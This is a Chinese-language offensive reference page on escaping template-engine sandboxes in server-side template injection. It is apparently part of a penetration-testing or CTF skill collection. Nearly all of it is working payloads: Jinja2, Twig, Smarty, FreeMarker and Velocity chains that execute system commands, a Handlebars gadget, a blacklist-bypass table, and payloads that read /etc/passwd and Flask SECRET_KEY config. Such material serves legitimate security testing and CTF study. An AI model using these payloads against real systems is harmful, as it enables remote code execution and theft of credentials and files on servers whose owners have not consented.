# SSTI 沙箱逃逸

本文件是 [ssti SKILL.md](../SKILL.md) 的沙箱被拦时的进阶逃逸。基础 payload 失败再读本文件。

## 1. Jinja2 沙箱逃逸

Jinja2 sandbox (`SandboxedEnvironment`) 禁了 `__globals__`/`__builtins__`/`__subclasses__` 直接访问，但仍有缺口。

### 路径 A：builtin 对象残留 globals
Jinja2 模板里可访问的 builtin（不受沙箱限制）：
- `cycler` / `joiner` / `namespace`（Jinja2 内置全局对象）
- `lipsum`（`{{ lipsum }}` 是 `generate_lorem_ipsum` 函数）
- `range` / `dict` / `request`（Flask 注入）
- `config` / `self`（Flask/Django 注入）

```text
{{ cycler.__init__.__globals__.os.popen('id').read() }}
{{ joiner.__init__.__globals__.os.popen('id').read() }}
{{ namespace.__init__.__globals__.os.popen('id').read() }}
{{ lipsum.__globals__.os.popen('id').read() }}
{{ url_for.__globals__.__builtins__.open('/etc/passwd').read() }}
{{ get_flashed_messages.__globals__.__builtins__.__import__('os').popen('id').read() }}
```

### 路径 B：`__class__.__mro__.__subclasses__()` 枚举
沙箱允许 `__class__` 反射（拦不了所有），遍历 `object` 的所有子类找 `os`/`subprocess.Popen`/`catch_warnings`/`socket`：

```text
# 1. 先 dump 所有子类名（找下标）
{{ ''.__class__.__mro__[1].__subclasses__() }}

# 2. 典型可 RCE 的子类
# catch_warnings (warnings 模块) → __globals__.os 
{{ ''.__class__.__mro__[1].__subclasses__()[<idx>].__init__.__globals__['__builtins__']['__import__']('os').popen('id').read() }}

# subprocess.Popen 直接 exec
{{ ''.__class__.__mro__[1].__subclasses__()[<idx>]('id',shell=True,stdout=-1).communicate() }}

# 带过滤的遍历找 catch_warnings
{% for c in ''.__class__.__mro__[1].__subclasses__() %}{% if 'catch_warnings' in c.__name__ %}{{ c.__init__.__globals__['__builtins__']['__import__']('os').popen('id').read() }}{% endif %}{% endfor %}
```

### 路径 C：绕 attribute 过滤（`__` 被拦）
```text
# + 号拼接 attribute 名
{{ ()|attr('\x5f\x5fclass\x5f\x5f') }}        # 等价 __class__
{{ request|attr("application")|attr("\x5f\x5fglobals\x5f\x5f") }}

# hex / unicode
{{ "\x5f\x5f" + "class" + "\x5f\x5f" }}

# format/map
{{ ()|attr(request.args.f) }}  # f=__class__ 通过请求参数绕黑名单
```

### 路径 D：读配置 / Flask 全局
```text
{{ config.items() }}              # Flask 配置，可能含 SECRET_KEY
{{ request.application.__globals__ }}  # Flask app globals
{{ self._TemplateReference__context.keys() }}  # 当前上下文所有对象
```

## 2. Twig 沙箱

`SandboxedExtension` 禁白名单外函数，可绕：

```text
# _self.env 反射
{{_self.env.registerUndefinedFilterCallback("system")}}{{_self.env.getFilter("id")}}

# Twig 2.x
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}

# 老版本 load template
{% set nt = _self.env.registerUndefinedFilterCallback %}{{nt("exec")}}{{_self.env.getFilter("id")}}
```

## 3. Smarty security policy

`SecurityPolicy` 禁 `{php}`/函数名白名单：

```text
{if exec('id')}{/if}               # if 表达式内可任何 PHP
{if system('id')}{/if}
{if passthru('id')}{/if}
{if system("id")}{else}{/if}

# 内置 object
{assign var="x" value="id"|system}
```

## 4. FreeMarker 沙箱

禁 `?new` 时：
```text
# ?api
${object?api.class.protectionDomain.classLoader.loadClass("java.lang.Runtime").getMethod("exec","".class).invoke(...)}

# 方括号语法（绕 <#assign 过滤）
[#assign x="freemarker.template.utility.Execute"?new()]${x("id")}

# object_constructor
${"freemarker.template.utility.ObjectConstructor"?new()("java.lang.ProcessBuilder",["id"]).start()}

# JythonRuntime（若 classpath 有 Jython）
<#assign value="freemarker.template.utility.JythonRuntime"?new()>${value.exec("id")}
```

## 5. Velocity 沙箱

`SecureUberspector` 拦反射时：
```text
# Reflection全禁 → 用 $class.inspect
$class.inspect("java.lang.Runtime").type.getRuntime().exec("id")

# 用 .class.forName
#set($e="exp")#set($c=$e.class.forName("java.lang.Runtime"))
$#set($m=$c.getMethod("exec",$e.class.forName("java.lang.String")))
$m.invoke($c.getMethod("getRuntime",null).invoke(null,null),"id")
```

## 6. Handlebars / EJS / Pug（Node）

Handlebars 本身无 RCE，需 prototype pollution gadget（见 [../prototype-pollution/SKILL.md](../../prototype-pollution/SKILL.md)）：
```text
# 先 prototype pollute（需应用有 merge sink），再 {{}}
# 经典长 gadget（pop/push split 串）
{{#with "s" as |string|}}
  {{#with "e"}}
    {{#with split as |conslist|}}
      {{this.pop}}
      {{this.push "lookup"}}
      {{#with split as |conslist|}}
        {{this.pop}}
        {{this.push "require"}}
        {{this.pop}}
        {{#each conslist}}
          {{#with (string.sub this 0)}}{{#with .}}{{this (conslist 0) (conslist 1)}}{{/with}}{{/with}}
        {{/each}}
      {{/with}}
    {{/with}}
  {{/with}}
{{/with}}
```

EJS / Pug 沙箱开后仍有 `global.process.mainModule` 链（见 [engine-fingerprint.md](engine-fingerprint.md)）。

## 7. CTF 常见过滤绕过总表

| 过滤 | 绕过 |
|---|---|
| `{{` `}}` | `\x7b\x7b` / `&#123;&#123;` / `{%set a=''%}{%print(a.__class__)%}` |
| `__` | `+` 拼接 / `\x5f\x5f` / `request\|attr(request.args.x)` |
| `os`/`system` | `popen`/`exec`/`subprocess.Popen`/`eval(__import__('os').system)` |
| `class` | `__bases__` / `__mro__` / `__subclasses__` 用 base 绕 |
| `config`/`self` | `cycler`/`joiner`/`namespace`/`lipsum` |
| `request` | `g`/`session`/`url_for`/`get_flashed_messages` |
| 数字 | `().__len__` / `dict(a=1)\|length` |
| 引号 | `request.args.a` 传参 |

## 8. 文件读优先

RCE 被强沙箱封死时先取文件读（指纹/凭据/源码）：
```text
# Jinja2 直接读
{{ ''.__class__.__mro__[1].__subclasses__()[<file-index>]('/etc/passwd').read() }}

# FreeMarker 读 resource
${object?api.class.classLoader.getResourceAsStream("/etc/passwd")}

# Velocity 读 classpath
$reader.class.forName("java.io.BufferedReader")
```
